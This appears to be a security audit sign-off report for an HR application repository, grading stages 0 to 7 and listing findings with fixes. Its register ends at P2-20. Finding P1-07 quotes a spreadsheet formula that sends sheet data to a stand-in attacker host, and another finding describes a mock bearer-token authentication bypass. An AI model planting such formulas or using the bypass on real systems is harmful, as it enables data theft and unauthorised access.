# Agentic HR: Master Audit Sign-Off Report (Stages 0 to 7)

*Consolidated from audit Parts 1, 2, 3, 4, 5A, 5B, 5C and 5D of `agentic-hr-orgn/agentic-hr` (single commit on `main`). 70 findings: 1 P0, 10 P1, 32 P2, 27 P3. All addenda and corrections from Parts 5C and 5D are applied inline. No new files were read for this report.*

## 1. Finalized executive enterprise readiness verdict

**(a) Any non-local deployment: No-Go.** P0-01 (hard-coded database role passwords in a public repo) and P1-01 (a missing `ENVIRONMENT` value enables mock authentication) must be fixed first.

**(b) Starting Stage 8 development: Conditional-Go.** Start only after Phase 1 in section 6 is complete: P0-01, P1-01, P1-03, P1-04, P1-06, P1-07, P2-08, P2-23, and the Sheets reconcile endpoint disabled (P1-10). Stage 8 recruitment reuses the same document, manager, parser, storage and connector code that carries these defects.

**Counting rule for statuses:** Blocked means the stage contains a P0, or a P1 that exposes or corrupts data, and cannot ship to a customer as it is. Needs Fixes means it can continue in development with the listed items open.

| Stage | Status | Assessment | Open finding IDs |
| --- | --- | --- | --- |
| 0 | Blocked | Strong production validators, but passwords are committed and defaults fail open. | P0-01, P1-01, P2-01, P2-05, P3-03, P3-06, P3-07, P3-08, P3-13 |
| 1 | Needs Fixes | Skeleton, migrations, lint, types and unit tests pass; hardening and test-auth leftovers remain. | P2-07, P2-23, P3-04, P3-05, P3-15 |
| 2 | Needs Fixes | Database isolation is strong (verified on the live schema); identity linking, one RLS branch and mutable audit-adjacent tables remain. | P2-02, P2-03, P2-04, P2-06, P2-24, P3-11, P3-12 |
| 3 | Blocked | Adapters have three P1 defects (false circuit-breaker trips, formula injection, fabricated reconcile data) and no sync scheduler. | P1-06, P1-07, P1-10, P2-20, P2-21, P2-22, P2-27, P2-28, P3-16, P3-17, P3-19, P3-20 |
| 4 | Blocked | A manager can read every employee's identity documents and edit any employee; files are unencrypted local or Drive storage. | P1-03, P2-08, P2-09, P2-17, P2-25, P2-30, P2-31, P3-01, P3-02, P3-24 |
| 5 | Needs Fixes | Retrieval filtering and Urdu normalisation are sound; chunker drops text and mislabels sections, and the vector index is global. | P1-02, P1-08, P2-13, P2-18, P2-32, P3-25 |
| 6 | Needs Fixes | Locking, ledger triggers and workflow determinism are sound; month lock is app-only and workflows have no compensation. | P2-10, P2-14, P2-19, P3-09, P3-10, P3-18, P3-26, P3-27 |
| 7 | Needs Fixes | Ownership, tool identity and internal-note filtering are sound; verification, abstention and routing have P1 gaps and the eval cannot catch them. | P1-04, P1-05, P1-09, P2-11, P2-12, P2-15, P2-16, P3-22 |

Cross-cutting UI items (all stages): P2-26, P2-29, P3-21, P3-23.

### Finalized 7-dimension scorecard

| Dimension | Score | Justification |
| --- | --- | --- |
| 1 Stage completeness | 5 | Stage features exist, but fabricated reconcile data, demo fallbacks in the UI and dead stub code mean several stages are not finished. |
| 2 Enterprise architecture and performance | 5 | Locking and workflow design are good; global vector index, 500-tenant cap, event-loop blocking, row-per-call sync and nested retries limit scale. |
| 3 Enterprise readiness and onboarding | 4 | Committed passwords, fail-open environment default, local-disk storage and no sync scheduler block deployment. |
| 4 Security, privacy and compliance | 5 | Database RLS, views, grants and token encryption are strong; manager over-access, formula injection and mock-auth leftovers are open. |
| 5 AI reliability and trustworthiness | 4 | Retrieval is permission-safe, but verification does not check claims, abstention can bypass checks, routing misses natural questions and the eval cannot detect wrong answers. |
| 6 UI/UX and accessibility | 5 | Loading, error and role states are good and type-safety is clean; fake data fallbacks, focus management, form errors and missing tokens remain. |
| 7 Test rigor | 5 | 370 of 388 backend and 67 of 67 web tests pass, but 17 depend on a runtime download, one headline negative test is invalid, and E2E for Stages 6 and 7 mocks the backend. |

## 2. Stage 0 to 7 requirements traceability matrix

Requirements follow the Solo Roadmap stage checklists. The repo's own stage specs were only skimmed in Part 1, so any row whose code was not read is marked Unverified.

| Stage | Requirement | Status | Code reference | Gaps / finding IDs |
| --- | --- | --- | --- | --- |
| 0 | Repo, ADRs, CLAUDE.md and AGENTS.md exist | Complete | `CLAUDE.md`, `AGENTS.md`, `docs/adr/` | P3-08 |
| 0 | Secrets kept out of git | Partial | `git grep` secret scan, `0003_enable_row_level_security.py:35-51` | P0-01, P3-07 |
| 0 | Environment validation, fail-closed config | Partial | `core/config.py:22,24,34,131-158` | P1-01, P2-01 |
| 0 | CI runs lint, tests and a contract drift check | Partial | `.github/workflows/ci.yml:102-104` | P2-05 |
| 0 | Minimal OAuth scopes documented | Unverified | `docs/oauth-scopes.md` not read | none |
| 0 | Reproducible dev setup (`make setup`, `make seed`) | Partial | `.env.example`, `scripts/seed.py` | P3-03, P3-13 |
| 1 | FastAPI skeleton with health, request-id logging and error format | Complete | `main.py`, `core/middleware.py` | P2-07 |
| 1 | Migrations apply cleanly | Complete | 18 migrations applied on a fresh database | P3-14 |
| 1 | Typed frontend client generated from OpenAPI | Complete | `packages/contracts`, `ci.yml:102-104` | none |
| 1 | Lint, type-check and unit tests | Complete | ruff, `tsc`, ESLint pass, 67 of 67 web tests | none |
| 1 | Test harness incl. browser smoke | Partial | `apps/web/e2e/*.spec.ts` | P2-15, P2-23 |
| 2 | Tenancy with forced RLS on every tenant table | Complete | live schema: all tenant tables forced, 4 policies each | P2-03 |
| 2 | Auth: token validation, roles, permission flags | Partial | `core/clerk.py:113-262`, `core/security.py` | P1-01, P2-01, P2-02 |
| 2 | Append-only audit log | Complete | live grants (INSERT and SELECT only) | P3-12 |
| 2 | Approvals engine with durable wait | Partial | `services/approval_service.py:228-240` | P3-11, P2-05 |
| 2 | Outbox and idempotency helpers | Partial | `leave_service.py:525-562`, `IdempotencyGate` | P3-09 |
| 2 | Field encryption (AES-256-GCM) | Partial | `core/encryption.py:199,320` read for key handling; rotation not read | P2-31 |
| 2 | Model gateway: routes, structured output, embeddings | Partial | `core/model_gateway.py` (embedding path read) | P2-11 |
| 2 | Rate limiting and tenant kill switch | Complete | `0009_tenant_kill_switch.py`, `core/rate_limit.py` | none |
| 3 | Connector interfaces and fakes | Partial | `integrations/base.py`, `fake/*.py` | P3-20 |
| 3 | Per-tenant OAuth with signed state and encrypted tokens | Complete | `endpoints/connectors.py` callback, `connector_service.py` | none |
| 3 | Read-only mode and circuit breaker | Partial | `services/connector_call_wrapper.py` | P1-06, P2-21 |
| 3 | Gmail, Drive, Sheets and Calendar adapters | Broken | `integrations/google/*.py` | P1-06, P1-07, P2-20, P2-22, P3-16, P3-17, P3-19 |
| 3 | Sheets sync queue and drift reconcile | Broken | `sheets_sync_service.py:204,422-600` | P1-10, P2-27, P2-28 |
| 3 | MCP tool exposure | Unverified | `mcp/*.py` (callers only) | none |
| 4 | Wizard with persisted steps and readiness gating | Partial | `components/onboarding/step5-test-launch.tsx:46` (frontend read); backend steps not read | P2-30 |
| 4 | Employees, profiles and role-based access | Partial | `employee_service.py:186-262,664-690` | P1-03, P2-08, P2-09 |
| 4 | Bulk Excel import with validation | Complete | `employee_import_service.py` (5 MB, 500 rows, formula neutralising) | none |
| 4 | Record Keeper: documents, encryption, expiry alerts | Partial | `employee_document_service.py:65-75,164`, `storage_helper.py` | P1-03, P2-17, P2-31 |
| 4 | `pub_employees` and `pub_documents_expiring` views | Complete | live schema (`security_invoker` views) | none |
| 5 | Ingestion: parse, OCR, clean, chunk, embed, index | Partial | `policy_parser.py`, `policy_chunker.py`, `policy_ingestion_service.py` | P1-08, P2-13, P2-18, P2-32, P3-25 |
| 5 | Versioning and publish approval | Complete | `policy_service.py` (`policy.publish`) | none |
| 5 | Hybrid retrieval with SQL visibility filters | Partial | `policy_search_service.py:322-345`, `0016:492-494` | P1-02 |
| 5 | Urdu normalisation and page quality scoring | Complete | `text_normalizer.py`, `policy_parser.py:113-178` | none |
| 5 | Gold set and recall at 5 of at least 90 percent | Unverified | eval harness exists; recall run not executed | P2-11 |
| 5 | Policy library and preview | Partial | `policy_service.py:538-585` verified; UI pages mostly unread | none |
| 6 | Leave rules, balances, ledger, accrual | Partial | `leave_service.py`, `0017` ledger triggers, `leave_accrual_workflow.py` | P2-17, P3-27 |
| 6 | Policy Check Engine as a pure function | Unverified | engine module not read | none |
| 6 | Balance reservation with row lock and outbox event | Complete | 30 `with_for_update` sites in `leave_service.py` | P3-09 |
| 6 | Durable leave workflow (remind, escalate, expire) | Partial | `leave_request_workflow.py` (deterministic) | P2-19, P3-18 |
| 6 | Approval side effects (attendance, balance, calendar) | Partial | `leave_service.py:1488-1566` | P2-10, P3-10 |
| 6 | Attendance entry, import, month lock, post-lock approval | Partial | `attendance_service.py:270-285,448,644,1096,1193` | P2-14 |
| 6 | `pub_attendance` and `pub_leave` views | Complete | live schema | none |
| 7 | Policy Brain graph | Partial | `policy_brain_graph.py:375-436,537-545,914-1170` | P1-04, P1-05, P1-09 |
| 7 | Tools use server-session identity | Complete | `policy_brain_tools.py` | P2-02 |
| 7 | Citation verification | Broken | `policy_brain_graph.py:375-436` | P1-04, P1-05 |
| 7 | Abstain and HR ticket escalation | Partial | `policy_brain_graph.py:1038` | P1-04, P2-12 |
| 7 | Chat API with session ownership | Complete | `api/v1/chat.py`, `chat_service.py` | none |
| 7 | Helpdesk tickets, internal notes, SLA | Partial | `ticket_service.py:850,1035`, `ticket_sla_workflow.py` | P2-19 |
| 7 | Chat and Helpdesk UI (streaming, citations, accessibility) | Partial | `use-chat.ts`, `citation-chips.tsx`, modals | P2-25, P2-29, P3-22 |
| 7 | Real-model eval and latency budget | Partial | `docs/stage-7-eval-results-real.md` (p95 44.6 s) | P2-11 |

## 3. Cross-stage chains, contract mismatches and Stage 8 to 14 blockers

### Compound chains

1. **Mock-auth chain (P1-01 + P2-23, with P3-04 and P3-05).** The backend accepts `Bearer mock:<email>:<org>` whenever `ENVIRONMENT` is unset (`config.py:22`, `clerk.py:113-143`), and the frontend ships a hard-coded owner token that any automated browser sends (`auth-header.ts:1,9-18,50-66`). CORS and middleware leftovers (`main.py:72-73`, `middleware.ts:20-33`) widen the surface. One missed environment variable gives owner access. Fix P1-01 first, then remove the bundle token.
2. **Manager impersonation chain (P1-03 + P2-08 + P2-02).** Any manager can edit another employee's email and reporting line (`employee_service.py:664-690`), the Policy Brain tools link logins to employees by email when the id link is missing (`policy_brain_tools.py:57-70`), and managers can open every employee's CNIC scans and contracts (`employee_document_service.py:65-75`). Taken together, a manager can read identity documents tenant-wide and could pull another employee's leave data. I did not reproduce the linking step.
3. **Tenant-wide connector outage (P1-06 + P2-31 + P1-03).** Drive-backed storage is chosen automatically when a tenant is connected (`policy_service.py:150-165`), and reading a file back runs the Drive adapter whose response check treats any body containing `invalid_grant` as an expired login (`drive_client.py:67`, `storage_helper.py:296`). The circuit breaker then pauses Gmail, Calendar, Sheets and Drive for the whole tenant (`connector_service.py:601-606`). A manager can upload such a file (`employee_document_service.py:164`). P2-22 then makes the lost emails permanent (`activities.py:428-433`).
4. **Sheets formula exfiltration (P1-07 + P2-08).** Synced fields are written with `USER_ENTERED` (`sheets_client.py:150,174`) and no sanitiser exists in `sheets_sync_service.py:296-326`. A manager who can set a name can plant a formula that sends HR's sheet data to an outside address when it is opened. The Stage 3 contract test locks the behaviour in (`test_google_contract_fixtures.py:213`).
5. **Sync that corrupts and then hides it (P1-10 + P2-27 + P2-30).** The reconcile function invents employee ids and departments and overwrites real cells (`sheets_sync_service.py:505-569`), the queue is only drained by a button (`connectors.py:596`), and the Settings page shows a mock connected connector when nothing is connected (`connector-store.ts:3-18`). An owner cannot tell what state the sheet is in.
6. **Confident wrong policy answers (P1-08 + P1-05 + P1-09 + P2-11).** The chunker drops short list items and mislabels sections (`policy_chunker.py:124-134`), the verifier accepts any valid chunk id without checking the claim (`policy_brain_graph.py:375-436`), natural personal-data questions are routed to policy search (`:223-342`), and the eval passes on a single keyword (`run_stage7_eval.py:549-551`). Nothing in the pipeline or tests would catch the result.
7. **Leave approvals that half-apply (P2-19 + P2-10 + P2-21 + P3-18).** Workflow activities have about six seconds of retry and no compensation (`leave_request_workflow.py:28-32`), the Calendar step is swallowed after commit (`leave_service.py:1488-1566`), and retries can duplicate writes. Outcomes depend on exactly when an outage hits.
8. **Scale ceiling (P1-02 + P2-17 + P2-28).** Vector search degrades for small tenants as the corpus grows, tenant 501 and above are skipped by scheduled jobs, and the Sheets processor makes one API call per row.

### Data and contract mismatches between stages

- Stage 3 reconcile reads `users` and `roles`, not the Stage 4 `employees` table (P1-10).
- Stage 4 wizard Step 1 depends on the connection status, but the Settings UI shows a mock connected state (P2-30).
- Stage 5 citations use section paths the Stage 5 chunker can corrupt (P1-08), and Stage 7 shows those paths to employees.
- Stage 6 attendance lock is enforced in five code paths, but nothing in the database protects locked rows (P2-14).
- `CLAUDE.md` calls Stage 8 payroll, while the Solo Roadmap's Stage 8 is recruitment and payroll is Stage 10. Decide this before starting.

### Blockers for Stages 8 to 14

| Upcoming stage | Blocking findings | Why |
| --- | --- | --- |
| 8 Recruitment | P1-03, P2-08, P2-13, P2-18, P2-31, P2-32, P1-06, P2-21 | CV intake reuses the parser, chunker, storage, document access, Gmail and Drive adapters, and needs 500 CVs in under two hours. |
| 9 Training and Performance | P2-17, P2-19, P3-27 | Scheduled jobs skip tenants after 500 and workflows lack compensation. |
| 10 Payroll | P2-14, P3-11, P2-17, P3-27 | Locked attendance must be tamper-proof, maker-checker is missing, and accrual must be correct. |
| 11 Compliance and complaints | P1-02, P1-05, P1-08, P3-12 | Law comparison reuses retrieval and verification, and complaint anonymity needs clean logs. |
| 12 Dashboards and reports | P2-30, P2-24, P2-26 | Fake fallbacks, cache isolation and missing design tokens. |
| 13 QA and security | P2-04, P2-05, P2-11, P2-15 | Tests must be hermetic, offline-capable, answer-level and unmocked. |
| 14 Deploy | P0-01, P1-01, P2-31, P2-07, P3-14 | Credentials, environment defaults, object storage, CSP and migration locking. |

## 4. Consolidated master findings register (70 findings)

Source Part is the audit part where the finding was first reported. Locations are `path:line` in the audited commit. Items marked (verified by test) were reproduced with a mock transport or a direct run. Items marked (read statically) come from reading the code and were not exploited.

### P0: Release blockers

#### P0-01: Hard-coded database role passwords in a public repository

- **Source Part:** 1
- **Stages:** 0, 2
- **Dimension:** 3, 4
- **Location:** `apps/api/alembic/versions/0003_enable_row_level_security.py:35-51`; `scripts/init-db.sql:10,30,32`
- **Problem and evidence:** Migration 0003 creates or resets the roles `agentic_hr_app` and `agentic_hr_migrator` with fixed password literals, and `init-db.sql` repeats them. The repository is public.
- **Impact:** Any environment that runs `alembic upgrade head` gets known credentials. If the database port is reachable, the app role can read all tenant data.
- **Fix:** Remove every `CREATE ROLE` and `ALTER ROLE ... PASSWORD` literal. Create the roles `NOLOGIN` in migrations and set passwords from environment variables in a separate provisioning script run by infrastructure. Add a test that fails if a migration contains `PASSWORD` followed by a quoted literal. Rotate every credential that was ever deployed.

### P1: Critical enterprise gaps

#### P1-01: A missing ENVIRONMENT value enables mock authentication

- **Source Part:** 1
- **Stages:** 0, 2
- **Dimension:** 4
- **Location:** `apps/api/app/core/config.py:22,24,34`; `apps/api/app/core/clerk.py:113-143`; `apps/api/app/core/security.py:44-55`
- **Problem and evidence (read statically):** `ENVIRONMENT` defaults to `development`, with `DEBUG` and fake integrations on. In that mode a `Bearer mock:<email>:<org_id>` token is accepted. The production validator only runs when a different value is set explicitly.
- **Impact:** One forgotten deployment variable gives authentication bypass to anyone who knows an email and an org id. The email and org id of the seeded tenant are public in the repository.
- **Fix:** Make `ENVIRONMENT` required with no default, fail startup unless it is development, test, staging or production, and make mock-token parsing and the legacy `get_current_tenant` importable only in development and test. Add tests: unset `ENVIRONMENT` refuses to boot, and mock tokens return 401 in staging and production.

#### P1-02: One global vector index with post-filtered tenant search

- **Source Part:** 1
- **Stages:** 5, 7
- **Dimension:** 2, 5
- **Location:** `apps/api/alembic/versions/0016_stage5_policy_ingestion_and_search.py:492-494`; `apps/api/app/services/policy_search_service.py:322-345`
- **Problem and evidence (read statically, not benchmarked):** A single HNSW index covers all tenants and the tenant filter is applied after the index scan. `hnsw.iterative_scan` is never set anywhere in `app/` or `alembic/`.
- **Impact:** As the corpus grows, small tenants get short or empty vector results, which show up as false 'not found in company policy' answers.
- **Fix:** Set `hnsw.iterative_scan = relaxed_order` and a bounded `hnsw.max_scan_tuples` per query (pgvector 0.8 or later), or use per-tenant partial indexes or exact scans for small tenants. Add a multi-tenant recall test with at least 12 tenants where one is small.

#### P1-03: Any Manager can read every employee's CNIC scans and contracts

- **Source Part:** 2
- **Stages:** 4, 2
- **Dimension:** 4
- **Location:** `apps/api/app/services/employee_document_service.py:65-75` (read and download), `:164` (upload); `models/employee_document.py:28` (type `cnic`); contrast `employee_service.py:186-196`
- **Problem and evidence:** `_can_read_employee_documents` returns true for any manager with no reporting-line check, while the CNIC number and bank account fields are limited to owner, HR head, payroll admin and the employee.
- **Impact:** A manager can download identity documents and contracts for the whole company, including other managers and executives, bypassing the field-level protection.
- **Fix:** Limit managers to documents of their direct reports (`employees.manager_id`) and allow `cnic` documents only for owner, HR head, payroll admin and the employee. Apply the rule to list, download and upload. Add 403 tests for non-reports.

#### P1-04: A reply marked abstained skips the citation check and the HR ticket

- **Source Part:** 2
- **Stage:** 7
- **Dimension:** 5
- **Location:** `apps/api/app/services/policy_brain_graph.py:390` (verifier), `:996` (flag taken from the model), `:1110` (routing), `:1038` (abstain node)
- **Problem and evidence (read statically):** A draft with `abstained=true`, a long answer and no citations makes `verify_policy_brain_answer` return valid, so the graph goes to `respond`. The abstain node, which replaces the text and creates the ticket, never runs.
- **Impact:** Uncited text can reach employees and the HR escalation is silently skipped.
- **Fix:** Treat `abstained=true` as valid only when the answer text is empty or equals the localized refusal. Otherwise fail verification so routing reaches `abstain_node`. Add a test with a long uncited abstained draft expecting the refusal and a ticket.

#### P1-05: The verifier checks that cited chunks exist, not that the answer is supported

- **Source Part:** 2
- **Stage:** 7
- **Dimension:** 5
- **Location:** `apps/api/app/services/policy_brain_graph.py:375-436`
- **Problem and evidence:** The check confirms the cited chunk ids were retrieved and visible to the user. Nothing compares the claims in `draft.answer` with the chunk text.
- **Impact:** A confident wrong number such as '30 days' with a valid citation passes, which is the failure a policy assistant must not have.
- **Fix:** Extract every number, duration, date and percentage from the answer (after Urdu and Arabic digit normalisation) and require each to appear in the cited chunks. Regenerate once on mismatch, then abstain. Add a model-based support check behind a flag.

#### P1-06: A response body containing `invalid_grant` trips the tenant-wide circuit breaker

- **Source Part:** 5A
- **Stages:** 3, 4, 5
- **Dimension:** 2, 3, 4
- **Location:** `integrations/google/drive_client.py:67`; `sheets_client.py:240`; `calendar_client.py:59`; used by `services/storage_helper.py:296`; breaker in `services/connector_service.py:601-606`
- **Problem and evidence (verified by test):** All three adapters test `'invalid_grant' in resp.text` on every response. A mock Drive download returning 200 with a file body containing that phrase raised `ConnectorAuthExpiredError`.
- **Impact:** The error marks the shared Google credential `needs_reconnect` and pauses jobs, which stops Gmail, Calendar, Sheets and Drive for the whole tenant. Any stored file read back from Drive-backed storage can trigger it, including a text file uploaded by a manager.
- **Fix:** Check the status code first and inspect the body only for 400 or 401 responses, parsing it as JSON and comparing the `error` field. Add tests with the phrase inside a 200 body for each adapter.

#### P1-07: Sheets sync writes values as USER\_ENTERED, so formulas execute

- **Source Part:** 5A (test addendum from 5D applied)
- **Stages:** 3, 4, 6
- **Dimension:** 4
- **Location:** `integrations/google/sheets_client.py:150,174`; row builders `services/sheets_sync_service.py:296-326`; locked in by `tests/test_google_contract_fixtures.py:213`
- **Problem and evidence (verified by test):** The adapter sent `=IMPORTDATA("https://evil.example/?"&B2)` verbatim with `valueInputOption=USER_ENTERED`. Names, emails, departments and leave data are written without sanitising. The Excel import neutralises formula characters, but create and edit through the API do not. The contract test at `test_google_contract_fixtures.py:213` asserts `valueInputOption == 'USER_ENTERED'`, so it must be updated with the fix.
- **Impact:** Anyone who can set an employee's name (managers can, see P2-08) can plant a formula that sends other sheet data to an outside address when HR opens the sheet.
- **Fix:** Write with `RAW` and also prefix values starting with `=`, `+`, `-` or `@` with an apostrophe. Change the assertion in `test_google_contract_fixtures.py:213` to `RAW` and add a test with a formula in every synced field.

#### P1-08: The chunker drops list items and mislabels sections (including ALL-CAPS labels)

- **Source Part:** 5A (ALL-CAPS addendum from 5C applied)
- **Stages:** 5, 7
- **Dimension:** 5
- **Location:** `apps/api/app/services/policy_chunker.py:124-125,129-134` (`_detect_heading`, `_ALL_CAPS_HEADING_RE`)
- **Problem and evidence (verified by test):** Any numbered line of 8 words or fewer without final punctuation is treated as a heading. A section with '1. Annual leave / 2. Sick leave / 3. Casual leave' and a paragraph lost the first two items, and the paragraph was indexed under `Leave Policy > 3. Casual leave`. Separately, an ALL-CAPS line such as `IMPORTANT` resets the section path (level 1) and is dropped from the text: in a test the following carry-forward paragraph was indexed as `HR Handbook > Important`, with its parent sections popped.
- **Impact:** Facts are silently missing from search and citations point to the wrong section. Labels such as NOTE, IMPORTANT, WARNING, ELIGIBILITY and EXCLUSIONS are common in policies.
- **Fix:** Treat numbered or ALL-CAPS lines as headings only when the parser marks them as styled headings and they are not consecutive list items. Never pop parent levels for them, and keep labels in the chunk text as a prefix. Add fixtures with lists, nested lists, Urdu numbered clauses and ALL-CAPS labels.

#### P1-09: Natural personal-data questions are routed to generic policy search

- **Source Part:** 5A
- **Stage:** 7
- **Dimension:** 5
- **Location:** `apps/api/app/services/policy_brain_graph.py:223-342`; `classify_node` at `:537-545`
- **Problem and evidence (verified by test):** Classification is a fixed phrase list in every mode with no model. Of 13 test questions, 'How many annual leaves do I have left?', 'What's my remaining casual leave?', 'How many days off do I have?', 'Is my leave approved?' and 'What is the status of the leave I applied last week?' all went to `policy_rag`.
- **Impact:** The headline use case returns the policy entitlement instead of the caller's balance or status, and it looks like a correct cited answer.
- **Fix:** Classify with the cheap model and a structured output schema, keeping the phrase list as a fallback and adding a first-person check. Add 30 natural English and Urdu phrasings to the eval set.

#### P1-10: `reconcile_drift` writes made-up employee data into the customer's Google Sheet

- **Source Part:** 5D
- **Stages:** 3, 4
- **Dimension:** 1, 2, 4
- **Location:** `apps/api/app/services/sheets_sync_service.py:422` (function), `:482` (`A2:F500`), `:505` (`select(User, Role.role_key)`), `:515` (`synthetic_profiles`), `:542-554` (invented ids, department `Engineering`), `:569` (hard-coded fallback list); caller `api/v1/endpoints/connectors.py:653`; test `tests/test_sheets_sync_and_drift.py:155`
- **Problem and evidence (read statically):** The 'authoritative' data comes from joining `users`, `memberships` and `roles`, never from `employees`. Ids are invented in email order (`EMP-101`, `EMP-102`, ...), every manager or employee gets department `Engineering` and a title equal to the role name, four test Gmail addresses map to fixed demo profiles, and with no users it falls back to a hard-coded `EMP-001` to `EMP-006` list. It appends missing rows and overwrites name, department, role and status cells that differ. The test passes against the synthetic profiles.
- **Impact:** A reconcile on a real tenant duplicates people under fake ids and overwrites real departments and titles. Adding one user shifts every invented id, and rows after row 500 are never checked.
- **Fix:** Rebuild the comparison from `employees` (employee code, name, department, job title, status), key rows by the real employee id, page through the whole sheet, and delete the synthetic profiles and fallback list. Disable the reconcile endpoint until then.

### P2: High-priority improvements (32)

| ID | Source | Stage(s) | Dim | Location | Core problem and evidence | Enterprise impact | Concrete fix |
| --- | --- | --- | --- | --- | --- | --- | --- |
| P2-01 | 1 | 0, 2 | 3, 4 | `core/config.py:82-84`; `core/clerk.py:246`; guard `config.py:131-158` | Clerk issuer and JWKS URL default to a specific dev Clerk instance; `azp` is only checked when configured; the production validator requires neither. | Tokens from the wrong Clerk instance can be accepted if the environment is incomplete. | Remove the defaults. Require `CLERK_ISSUER`, `CLERK_JWKS_URL` and `CLERK_AUTHORIZED_PARTY` in production, always check `azp`, and add startup tests. |
| P2-02 | 1 | 2, 7 | 4 | `services/policy_brain_tools.py:57-70` | If no `user_id` link exists, the employee is matched by email alone. | A login with an unverified or reused email can read another employee's leave data. | Link only through `employees.user_id`; if a fallback stays, require the verified-email claim and a unique match in the tenant. Add a test. |
| P2-03 | 1 | 2 | 4 | `alembic/versions/0003_enable_row_level_security.py:161` | `users_select_policy` has a branch `email = app.clerk_user_id`; mock tokens put an email in that setting. | Dev-only identity logic sits inside a production RLS policy. | New migration replacing the policy without the email branch; fix any tests that relied on it. |
| P2-04 | 1 | 2 | 7 | `tests/test_multi_tenant_isolation.py:481-498`; `tests/isolation_harness.py:200-225`; `scripts/seed.py:866` | The negative test uses `user_test_candidate2_06`, who is also a manager and HR head in Globex, so `/auth/me` returns 200 instead of 403. 236 tests also error without a seeded database. | The headline 'no membership' test does not prove its claim and tests depend on shared seeded state. | Use a principal with no cross-tenant membership, build per-test tenants, and stop seeding a cross-company HR-head user outside fixtures. |
| P2-05 | 1 | 0, 1 | 7 | 9 files using `WorkflowEnvironment`, e.g. `tests/test_approval_workflow.py`, `test_stage6_leave_workflow_and_concurrency.py`, `test_stage7_helpdesk_and_sla.py` | 17 tests download the Temporal test server at run time and failed offline. | Approval, leave, expiry-scan and SLA coverage is flaky or absent without internet. | Pin and cache the binary in CI, or run the dev server as a CI service, and document an offline path. |
| P2-06 | 1 | 2 | 4 | `scripts/init-db.sql` (default privileges); live grants | Default privileges give the app role all DML on every new table; `chat_messages`, `answer_feedback` and `outbox_events` allow update and delete. | Audit-relevant records can be altered by any app bug. | Replace blanket defaults with explicit per-table grants; revoke update and delete on `chat_messages`; review the other two; add a privilege test. |
| P2-07 | 1 | 0, 1 | 4 | `apps/web/next.config.mjs:5-10`; `apps/api/app/main.py:52-53` | No Content-Security-Policy; `/docs` and `/redoc` are open in every environment. | Larger XSS blast radius and API surface disclosure. | Add a CSP (report-only, then enforced); disable docs and OpenAPI outside development; test both. |
| P2-08 | 2 | 4 | 4 | `services/employee_service.py:200-201,664-690`; `endpoints/employees.py:139-146` | Any manager can edit any employee; no reporting-line check, and email and manager are editable. | Cross-team tampering; feeds the chains with P2-02 and P1-07. | Restrict managers to direct reports; keep email, manager, status and employment-type changes to HR roles; add tests. |
| P2-09 | 2 | 4 | 4, 6 | `endpoints/employees.py:60-68,119-124`; `employee_service.py:205-262` | Every logged-in user can list and open every employee profile (sensitive fields are gated). | Company-wide exposure of names, emails, phones and status. | Define visible fields per role, give Employees a reduced directory, and add per-role tests. |
| P2-10 | 2 | 6 | 2 | `services/leave_service.py:1488-1566` | Calendar creation after commit is swallowed on failure with no retry. | An approved leave silently never reaches the Calendar. | Write a `calendar.event.requested` outbox event in the approval transaction and let the publisher retry with a visible failed state. |
| P2-11 | 2 | 7 | 5, 7 | `evals/run_stage7_eval.py:549-551`; `policy_brain_graph.py:805,885,928`; `docs/stage-7-eval-results-real.md` | A case passes if the answer contains any one keyword; fake mode replaces classify, grade and answer nodes in CI; the real run used one model for cheap and strong routes; p95 latency 44.6 s. | Wrong answers pass the eval and the real-model path is untested in CI. | Add exact-number and refusal assertions, a faithfulness score, a nightly real-model job, a latency budget, and a separate strong-route run. |
| P2-12 | 2 | 7 | 5 | `policy_brain_graph.py:1038` | Every abstention opens an HR ticket; chat allows 30 messages per minute per user. | One user can flood HR with tickets. | Reuse an open ticket per session and topic and cap automatic tickets per user per hour. |
| P2-13 | 3 | 5 | 2, 4 | `services/policy_parser.py`; `services/storage_helper.py:24` | No page, time or decompression limits; only a 10 MB byte cap. | One file can pin a worker. | Cap pages and extracted characters, check decompressed DOCX size, and parse in a resource-limited subprocess with a timeout. |
| P2-14 | 3 | 6 | 2, 4 | `services/attendance_service.py:270-285` (used at `:448,644,1096,1193`); `alembic/versions/0017_stage6_leave_and_attendance.py:847-876` | Month lock is enforced only in application code; triggers exist only on `leave_ledger`. | Any new writer can change locked attendance after payroll is calculated. | Add a trigger blocking update and delete on locked rows unless the approved post-lock path sets a session flag; test every writer. |
| P2-15 | 3 | 5, 6, 7 | 6, 7 | `apps/web/e2e/stage6.spec.ts` (18 mocks, 2 tests); `stage7.spec.ts` (15 mocks, 3 tests); `apps/web/package.json` | Stage 6 and 7 browser journeys mock the backend; no axe dependency despite 472 aria attributes. | UI and API drift goes unseen and accessibility is unverified. | Run a seeded backend in CI, keep one unmocked journey per stage, add `@axe-core/playwright` with zero serious violations as the pass condition. |
| P2-16 | 3 | 7 | 6 | `components/layout/sidebar.tsx:42-43`; `app/(dashboard)/candidates/page.tsx:124,128` | Placeholder 'Candidates' and 'Code Tester' pages are linked in the navigation with disabled buttons. | Customers see features that do not exist. | Hide behind a feature flag and return not-found while off. |
| P2-17 | 4 | 4, 6 | 2, 3 | `workflows/document_expiry_workflow.py:60-61`; `leave_accrual_workflow.py:71-72,135-136`; `0015_document_scan_tenant_discovery.py:43-44`; `services/document_expiry_service.py:62` | Tenant discovery returns at most 500 ids with no paging. | Tenant 501 and above never get expiry alerts, leave accrual or carry-forward, with no error. | Page with a keyset cursor or start one child workflow per tenant; test with 1,200 tenants. |
| P2-18 | 5A | 5 | 5 | `services/policy_chunker.py:195-208` | A paragraph with no sentence terminator becomes one chunk (25,000 characters, about 9,600 estimated tokens against a 600 limit). | Embedding input is truncated or fails, so the tail is not searchable. | Add a hard word-level split at `max_tokens` and assert every chunk fits before embedding. |
| P2-19 | 5A | 6, 7 | 2 | `workflows/leave_request_workflow.py:28-32,209-217`; `workflows/ticket_sla_workflow.py` | Terminal activities have 3 attempts at about 2 and 4 seconds and no compensation or error handling. | A short outage during approval fails the workflow, leaving a reserved balance and a pending request. | Long retries with capped backoff for terminal activities, catch `ActivityError` to compensate and alert, and add a sweeper for stuck requests. |
| P2-20 | 5A | 3 | 4 | `integrations/google/drive_client.py:100-107,238-241`; `sheets_client.py:72,128,149,173`; `endpoints/connectors.py:695-700` | Drive queries and Sheets ranges are built from raw text; `name = 'Karim's Traders'` failed with a 400 (verified by test). | Company names with an apostrophe break onboarding and a manager can alter the query. | Escape `\` and `'`, validate ids, URL-encode ranges. |
